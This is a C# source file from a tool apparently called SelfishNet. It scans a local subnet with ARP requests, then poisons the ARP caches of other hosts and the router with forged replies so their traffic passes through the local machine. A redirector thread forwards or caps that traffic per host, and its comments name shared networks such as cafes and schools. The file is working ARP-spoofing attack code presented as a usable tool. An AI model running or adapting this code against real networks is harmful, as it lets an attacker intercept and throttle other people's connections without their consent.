using PcapNet;
using System;
using System.Collections.Generic;
using System.Net;
using System.Net.NetworkInformation;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;

namespace SelfishNetv3
{
#pragma warning disable  // Falta el comentario XML para el tipo o miembro visible públicamente
    public class CArp : IDisposable
    {
        private volatile bool isListeningArp;
        private volatile bool isRedirecting;
        private volatile bool isDiscovering;
        private volatile bool isDisposed;

        private PcList pcList;
        private NetworkInterface nicNet;
        private CPcapNet pcaparp;
        private CPcapNet pcapredirect;

        private readonly object arpSendLock = new object();
        private readonly object redirectSendLock = new object();

        private Thread arpListenerThread;
        private Thread redirectorThread;
        private Thread discoveringThread;

        private EventWaitHandle arpListenerThreadTerminated;
        private EventWaitHandle redirectorThreadTerminated;
        private EventWaitHandle discovererThreadTerminated;

        public byte[] localIP;
        public byte[] localMAC;
        public byte[] netmask;
        public byte[] routerIP;
        public byte[] routerMAC;
        public byte[] broadcastMac;

        public event EventHandler DiscoveryFinished;

        public bool IsDiscovering { get { return isDiscovering; } }
        public bool IsRedirecting { get { return isRedirecting; } }
        public bool IsListeningArp { get { return isListeningArp; } }

        private const uint MaxScanHosts = 1024;

        private static uint BytesToUInt(byte[] bytes)
        {
            return ((uint)bytes[0] << 24) | ((uint)bytes[1] << 16) | ((uint)bytes[2] << 8) | bytes[3];
        }

        private static byte[] UIntToBytes(uint value)
        {
            return new byte[]
            {
                (byte)((value >> 24) & 0xFF),
                (byte)((value >> 16) & 0xFF),
                (byte)((value >> 8) & 0xFF),
                (byte)(value & 0xFF)
            };
        }

        private void discoverer()
        {
            isDiscovering = true;
            try
            {
                if (localIP == null || netmask == null || localIP.Length < 4 || netmask.Length < 4)
                {
                    return;
                }

                // Make sure router is queried first
                if (routerIP != null && routerIP.Length == 4)
                {
                    findMacBytes(routerIP);
                }

                uint ipVal = BytesToUInt(localIP);
                uint maskVal = BytesToUInt(netmask);
                uint network = ipVal & maskVal;
                uint broadcast = network | ~maskVal;

                if (broadcast <= network + 1)
                {
                    return;
                }

                uint startHost = network + 1;
                uint endHost = broadcast - 1;
                uint totalHosts = endHost - startHost + 1;

                // For very large subnets (/21, /20, /16 in cafes/schools), scan around localIP first
                // and cap at MaxScanHosts so the app never stalls scanning 65,000+ IPs.
                uint localClassCStart = (ipVal & 0xFFFFFF00u) + 1u;
                uint localClassCEnd = (ipVal | 0x000000FFu) - 1u;
                if (localClassCStart < startHost) localClassCStart = startHost;
                if (localClassCEnd > endHost) localClassCEnd = endHost;

                // Phase 1: Scan local /24 first for fast initial results
                for (uint addr = localClassCStart; addr <= localClassCEnd; addr++)
                {
                    if (!isDiscovering || isDisposed)
                    {
                        return;
                    }
                    if (pcList.MaxClients > 0 && pcList.ClientCount >= pcList.MaxClients)
                    {
                        return;
                    }
                    if (addr == ipVal)
                    {
                        continue;
                    }
                    findMacBytes(UIntToBytes(addr));
                    Thread.Sleep(4);
                }

                // Phase 2: If subnet is larger than /24, scan remaining hosts up to MaxScanHosts
                if (totalHosts > 254)
                {
                    uint scanStart = startHost;
                    uint scanEnd = endHost;
                    if (totalHosts > MaxScanHosts)
                    {
                        uint half = MaxScanHosts / 2;
                        scanStart = (ipVal > startHost + half) ? (ipVal - half) : startHost;
                        scanEnd = scanStart + MaxScanHosts - 1;
                        if (scanEnd > endHost)
                        {
                            scanEnd = endHost;
                            scanStart = (scanEnd >= MaxScanHosts) ? (scanEnd - MaxScanHosts + 1) : startHost;
                        }
                    }

                    for (uint addr = scanStart; addr <= scanEnd; addr++)
                    {
                        if (!isDiscovering || isDisposed)
                        {
                            return;
                        }
                        if (pcList.MaxClients > 0 && pcList.ClientCount >= pcList.MaxClients)
                        {
                            return;
                        }
                        if (addr >= localClassCStart && addr <= localClassCEnd)
                        {
                            continue;
                        }
                        findMacBytes(UIntToBytes(addr));
                        Thread.Sleep(4);
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("[discoverer] " + ex.Message);
            }
            finally
            {
                isDiscovering = false;
                try { discovererThreadTerminated.Set(); } catch { }
                EventHandler handler = DiscoveryFinished;
                if (handler != null && !isDisposed)
                {
                    try { handler(this, EventArgs.Empty); } catch { }
                }
            }
        }

        private void redirector()
        {
            byte[] pkt_data = null;
            packet_headers pkt_hdr = null;
            isRedirecting = true;
            try
            {
                byte[] srcMac = new byte[6];
                byte[] srcIp = new byte[4];
                byte[] dstIp = new byte[4];

                PC router = pcList.getRouter();
                if (router != null && router.mac != null)
                {
                    routerMAC = router.mac.GetAddressBytes();
                }
                if (routerMAC == null)
                {
                    isRedirecting = false;
                    return;
                }

                while (isRedirecting && !isDisposed)
                {
                    int res = pcapredirect.pcapnet_next_ex(out pkt_hdr, out pkt_data);
                    if (res <= 0 || pkt_data == null || pkt_hdr == null || pkt_data.Length < 34)
                    {
                        if (res < 0)
                        {
                            Thread.Sleep(5);
                        }
                        continue;
                    }

                    Array.Copy(pkt_data, 6, srcMac, 0, 6);
                    if (tools.areValuesEqual(srcMac, localMAC))
                    {
                        Array.Copy(pkt_data, 26, srcIp, 0, 4);
                        if (tools.areValuesEqual(srcIp, localIP))
                        {
                            PC localPc = pcList.getLocalPC();
                            if (localPc != null)
                            {
                                localPc.nbPacketSentSinceLastReset += (int)pkt_hdr.caplen;
                            }
                        }
                        continue;
                    }

                    if (tools.areValuesEqual(srcMac, routerMAC))
                    {
                        Array.Copy(pkt_data, 30, dstIp, 0, 4);
                        if (tools.areValuesEqual(dstIp, localIP))
                        {
                            PC localPc = pcList.getLocalPC();
                            if (localPc != null)
                            {
                                localPc.nbPacketReceivedSinceLastReset += (int)pkt_hdr.caplen;
                            }
                            continue;
                        }
                        PC pcFromIP = pcList.getPCFromIP(dstIp);
                        if (pcFromIP != null && pcFromIP.mac != null)
                        {
                            int capDown = pcFromIP.capDown;
                            if ((capDown == 0 || capDown > pcFromIP.nbPacketReceivedSinceLastReset) && pcFromIP.redirect)
                            {
                                Array.Copy(pcFromIP.mac.GetAddressBytes(), 0, pkt_data, 0, 6);
                                Array.Copy(localMAC, 0, pkt_data, 6, 6);
                                lock (redirectSendLock)
                                {
                                    pcapredirect.pcapnet_sendpacket(pkt_data);
                                }
                                pcFromIP.nbPacketReceivedSinceLastReset += (int)pkt_hdr.caplen;
                            }
                        }
                        continue;
                    }

                    Array.Copy(pkt_data, 30, dstIp, 0, 4);
                    if (tools.areValuesEqual(dstIp, localIP))
                    {
                        continue;
                    }

                    PC pcFromMac = pcList.getPCFromMac(srcMac);
                    if (pcFromMac != null)
                    {
                        int capUp = pcFromMac.capUp;
                        if ((capUp == 0 || capUp > pcFromMac.nbPacketSentSinceLastReset) && pcFromMac.redirect)
                        {
                            Array.Copy(routerMAC, 0, pkt_data, 0, 6);
                            Array.Copy(localMAC, 0, pkt_data, 6, 6);
                            lock (redirectSendLock)
                            {
                                pcapredirect.pcapnet_sendpacket(pkt_data);
                            }
                            pcFromMac.nbPacketSentSinceLastReset += (int)pkt_hdr.caplen;
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("[redirector] " + ex.Message);
            }
            finally
            {
                isRedirecting = false;
                try { redirectorThreadTerminated.Set(); } catch { }
            }
        }

        private void arpListener()
        {
            byte[] pkt_data = null;
            packet_headers pkt_hdr = null;
            isListeningArp = true;
            try
            {
                byte[] ethSrcMac = new byte[6];
                while (isListeningArp && !isDisposed)
                {
                    int res = pcaparp.pcapnet_next_ex(out pkt_hdr, out pkt_data);
                    if (res <= 0 || pkt_data == null || pkt_data.Length < 42)
                    {
                        if (res < 0)
                        {
                            Thread.Sleep(5);
                        }
                        continue;
                    }

                    Array.Copy(pkt_data, 6, ethSrcMac, 0, 6);
                    if (tools.areValuesEqual(ethSrcMac, localMAC))
                    {
                        continue;
                    }

                    // ARP Reply opcode == 2
                    if (pkt_data[21] == 2)
                    {
                        byte[] senderIp = new byte[4];
                        byte[] senderMac = new byte[6];
                        Array.Copy(pkt_data, 22, senderMac, 0, 6);
                        Array.Copy(pkt_data, 28, senderIp, 0, 4);

                        // Ignore 0.0.0.0 replies
                        if (senderIp[0] == 0 && senderIp[1] == 0 && senderIp[2] == 0 && senderIp[3] == 0)
                        {
                            continue;
                        }

                        PC pc = new PC();
                        pc.ip = new IPAddress(senderIp);
                        pc.mac = new PhysicalAddress(senderMac);
                        pc.capDown = 0;
                        pc.capUp = 0;
                        pc.isLocalPc = false;
                        pc.name = string.Empty;
                        pc.nbPacketReceivedSinceLastReset = 0;
                        pc.nbPacketSentSinceLastReset = 0;
                        pc.redirect = true;
                        pc.timeSinceLastRarp = DateTime.Now;
                        pc.totalPacketReceived = 0;
                        pc.totalPacketSent = 0;

                        if (routerIP != null && tools.areValuesEqual(senderIp, routerIP))
                        {
                            byte[] rMac = new byte[6];
                            Array.Copy(senderMac, 0, rMac, 0, 6);
                            routerMAC = rMac;
                            pc.isGateway = true;
                        }
                        else
                        {
                            pc.isGateway = false;
                        }

                        pcList.addPcToList(pc);
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("[arpListener] " + ex.Message);
            }
            finally
            {
                isListeningArp = false;
                try { arpListenerThreadTerminated.Set(); } catch { }
            }
        }

        public CArp(NetworkInterface nic, PcList pclist)
        {
            pcList = pclist;
            nicNet = nic;
            IPInterfaceProperties ipProps = nicNet.GetIPProperties();
            for (int num = 0; num < ipProps.UnicastAddresses.Count; num++)
            {
                if (!Convert.ToString(ipProps.UnicastAddresses[num].Address.AddressFamily).EndsWith("V6"))
                {
                    localIP = ipProps.UnicastAddresses[num].Address.GetAddressBytes();
                    if (ipProps.UnicastAddresses[num].IPv4Mask != null)
                    {
                        netmask = ipProps.UnicastAddresses[num].IPv4Mask.GetAddressBytes();
                    }
                }
            }
            localMAC = nicNet.GetPhysicalAddress().GetAddressBytes();
            if (ipProps.GatewayAddresses.Count > 0)
            {
                routerIP = ipProps.GatewayAddresses[0].Address.GetAddressBytes();
            }
            broadcastMac = new byte[] { 255, 255, 255, 255, 255, 255 };
            pcaparp = new CPcapNet();
            pcapredirect = new CPcapNet();
            arpListenerThreadTerminated = new EventWaitHandle(false, EventResetMode.AutoReset);
            redirectorThreadTerminated = new EventWaitHandle(false, EventResetMode.AutoReset);
            discovererThreadTerminated = new EventWaitHandle(false, EventResetMode.AutoReset);
            isListeningArp = false;
            isDiscovering = false;
            isRedirecting = false;
            isDisposed = false;
        }

        public void PCArp()
        {
            stopArpDiscovery();
            stopRedirector();
            completeUnspoof();
            stopArpListener();
        }

        private void sendArpPacketSafe(byte[] packet)
        {
            if (isDisposed || pcaparp == null || pcaparp.nicHandle == IntPtr.Zero)
            {
                return;
            }
            lock (arpSendLock)
            {
                try
                {
                    pcaparp.pcapnet_sendpacket(packet);
                }
                catch (Exception ex)
                {
                    Console.WriteLine("[sendArpPacketSafe] " + ex.Message);
                }
            }
        }

        public void Spoof(IPAddress ip1, IPAddress ip2)
        {
            if (isDisposed || ip1 == null || ip2 == null)
            {
                return;
            }
            PC pc1 = pcList.getPCFromIP(ip1.GetAddressBytes());
            PC pc2 = pcList.getPCFromIP(ip2.GetAddressBytes());
            if (pc1 != null && pc2 != null && pc1.mac != null && pc2.mac != null)
            {
                byte[] mac1 = pc1.mac.GetAddressBytes();
                byte[] mac2 = pc2.mac.GetAddressBytes();
                byte[] bytesIp1 = pc1.ip.GetAddressBytes();
                byte[] bytesIp2 = pc2.ip.GetAddressBytes();

                sendArpPacketSafe(buildArpPacket(mac1, localMAC, 2, localMAC, bytesIp2, mac1, bytesIp1));
                sendArpPacketSafe(buildArpPacket(mac2, localMAC, 2, localMAC, bytesIp1, mac2, bytesIp2));
                sendArpPacketSafe(buildArpPacket(localMAC, mac2, 2, mac2, bytesIp2, localMAC, localIP));
                sendArpPacketSafe(buildArpPacket(localMAC, localMAC, 2, mac1, bytesIp1, localMAC, localIP));
            }
        }

        public void UnSpoof(IPAddress ip1, IPAddress ip2)
        {
            if (isDisposed || ip1 == null || ip2 == null)
            {
                return;
            }
            PC pc1 = pcList.getPCFromIP(ip1.GetAddressBytes());
            PC pc2 = pcList.getPCFromIP(ip2.GetAddressBytes());
            if (pc1 != null && pc2 != null && pc1.mac != null && pc2.mac != null)
            {
                byte[] mac1 = pc1.mac.GetAddressBytes();
                byte[] mac2 = pc2.mac.GetAddressBytes();
                byte[] bytesIp1 = pc1.ip.GetAddressBytes();
                byte[] bytesIp2 = pc2.ip.GetAddressBytes();

                sendArpPacketSafe(buildArpPacket(mac1, mac2, 1, mac2, bytesIp2, broadcastMac, bytesIp1));
                sendArpPacketSafe(buildArpPacket(mac2, mac1, 1, mac1, bytesIp1, broadcastMac, bytesIp2));
            }
        }

        public void findMacRouter()
        {
            if (routerIP != null && routerIP.Length == 4)
            {
                findMacBytes(routerIP);
            }
        }

        private void findMacBytes(byte[] targetIpBytes)
        {
            if (isDisposed || targetIpBytes == null || targetIpBytes.Length != 4)
            {
                return;
            }
            lock (arpSendLock)
            {
                string err = null;
                if (pcaparp.nicHandle == IntPtr.Zero && !pcaparp.pcapnet_openLive(nicNet.Id, 65535, 0, 1, err))
                {
                    return;
                }
                try
                {
                    pcaparp.pcapnet_sendpacket(buildArpPacket(broadcastMac, localMAC, 1, localMAC, localIP, broadcastMac, targetIpBytes));
                }
                catch (Exception ex)
                {
                    Console.WriteLine("[findMacBytes] " + ex.Message);
                }
            }
        }

        public void findMac(string ip)
        {
            IPAddress parsed;
            if (!IPAddress.TryParse(ip, out parsed))
            {
                return;
            }
            findMacBytes(parsed.GetAddressBytes());
        }

        public int startRedirector()
        {
            if (isDisposed)
            {
                return -1;
            }
            PC router = pcList.getRouter();
            if (router != null && router.mac != null)
            {
                routerMAC = router.mac.GetAddressBytes();
            }
            if (routerMAC == null)
            {
                return -3; // Router MAC not discovered yet
            }

            string err = null;
            if (pcapredirect.nicHandle == IntPtr.Zero && !pcapredirect.pcapnet_openLive(nicNet.Id, 65535, 0, 1, err))
            {
                return -1;
            }
            if (pcapredirect.pcapnet_setFilter("ip", uint.MaxValue) != 0)
            {
                return -2;
            }
            if (!isRedirecting)
            {
                redirectorThreadTerminated.Reset();
                redirectorThread = new Thread(redirector);
                redirectorThread.IsBackground = true;
                redirectorThread.Name = "SelfishNet_Redirector";
                redirectorThread.Start();
            }
            return 0;
        }

        public void stopRedirector()
        {
            if (isRedirecting)
            {
                isRedirecting = false;
                try { redirectorThreadTerminated.WaitOne(2000); } catch { }
            }
        }

        public int startArpListener()
        {
            if (isDisposed)
            {
                return -1;
            }
            string err = null;
            lock (arpSendLock)
            {
                if (pcaparp.nicHandle == IntPtr.Zero && !pcaparp.pcapnet_openLive(nicNet.Id, 65535, 0, 1, err))
                {
                    return -1;
                }
                if (pcaparp.pcapnet_setFilter("arp", uint.MaxValue) != 0)
                {
                    return -2;
                }
            }
            if (!isListeningArp)
            {
                arpListenerThreadTerminated.Reset();
                arpListenerThread = new Thread(arpListener);
                arpListenerThread.IsBackground = true;
                arpListenerThread.Name = "SelfishNet_ArpListener";
                arpListenerThread.Start();
            }
            return 0;
        }

        public void stopArpListener()
        {
            if (isListeningArp)
            {
                isListeningArp = false;
                try { arpListenerThreadTerminated.WaitOne(2000); } catch { }
            }
        }

        public int startArpDiscovery()
        {
            if (isDisposed)
            {
                return -1;
            }
            string err = null;
            lock (arpSendLock)
            {
                if (pcaparp.nicHandle == IntPtr.Zero && !pcaparp.pcapnet_openLive(nicNet.Id, 65535, 0, 1, err))
                {
                    return -1;
                }
            }
            if (!isDiscovering)
            {
                discovererThreadTerminated.Reset();
                discoveringThread = new Thread(discoverer);
                discoveringThread.IsBackground = true;
                discoveringThread.Name = "SelfishNet_Discoverer";
                discoveringThread.Start();
            }
            return 0;
        }

        public void stopArpDiscovery()
        {
            if (isDiscovering)
            {
                isDiscovering = false;
                try { discovererThreadTerminated.WaitOne(2000); } catch { }
            }
        }

        public void completeUnspoof()
        {
            PC router = pcList.getRouter();
            if (router == null)
            {
                return;
            }
            List<PC> snapshot = pcList.GetSnapshot();
            for (int i = 0; i < snapshot.Count; i++)
            {
                PC target = snapshot[i];
                if (target != null && !target.isGateway && !target.isLocalPc)
                {
                    UnSpoof(target.ip, router.ip);
                }
            }
        }

        public byte[] buildArpPacket(byte[] destMac, byte[] srcMac, short arpType, byte[] arpSrcMac, byte[] arpSrcIp, byte[] arpDestMac, byte[] arpDestIP)
        {
            byte[] array = new byte[42];
            Array.Copy(destMac, 0, array, 0, 6);
            Array.Copy(srcMac, 0, array, 6, 6);
            array[12] = 8;
            array[13] = 6;
            array[14] = 0;
            array[15] = 1;
            array[16] = 8;
            array[17] = 0;
            array[18] = 6;
            array[19] = 4;
            array[20] = 0;
            array[21] = (byte)arpType;
            Array.Copy(arpSrcMac, 0, array, 22, 6);
            Array.Copy(arpSrcIp, 0, array, 28, 4);
            Array.Copy(arpDestMac, 0, array, 32, 6);
            Array.Copy(arpDestIP, 0, array, 38, 4);
            return array;
        }

        protected virtual void Dispose([MarshalAs(UnmanagedType.U1)] bool disposing)
        {
            if (isDisposed)
            {
                return;
            }
            if (disposing)
            {
                PCArp();
                isDisposed = true;
                try { arpListenerThreadTerminated.Close(); } catch { }
                try { redirectorThreadTerminated.Close(); } catch { }
                try { discovererThreadTerminated.Close(); } catch { }
            }
            else
            {
                isDisposed = true;
            }
        }

        public void Dispose()
        {
            Dispose(true);
            GC.SuppressFinalize(this);
        }
    }
#pragma warning restore  // Falta el comentario XML para el tipo o miembro visible públicamente
}
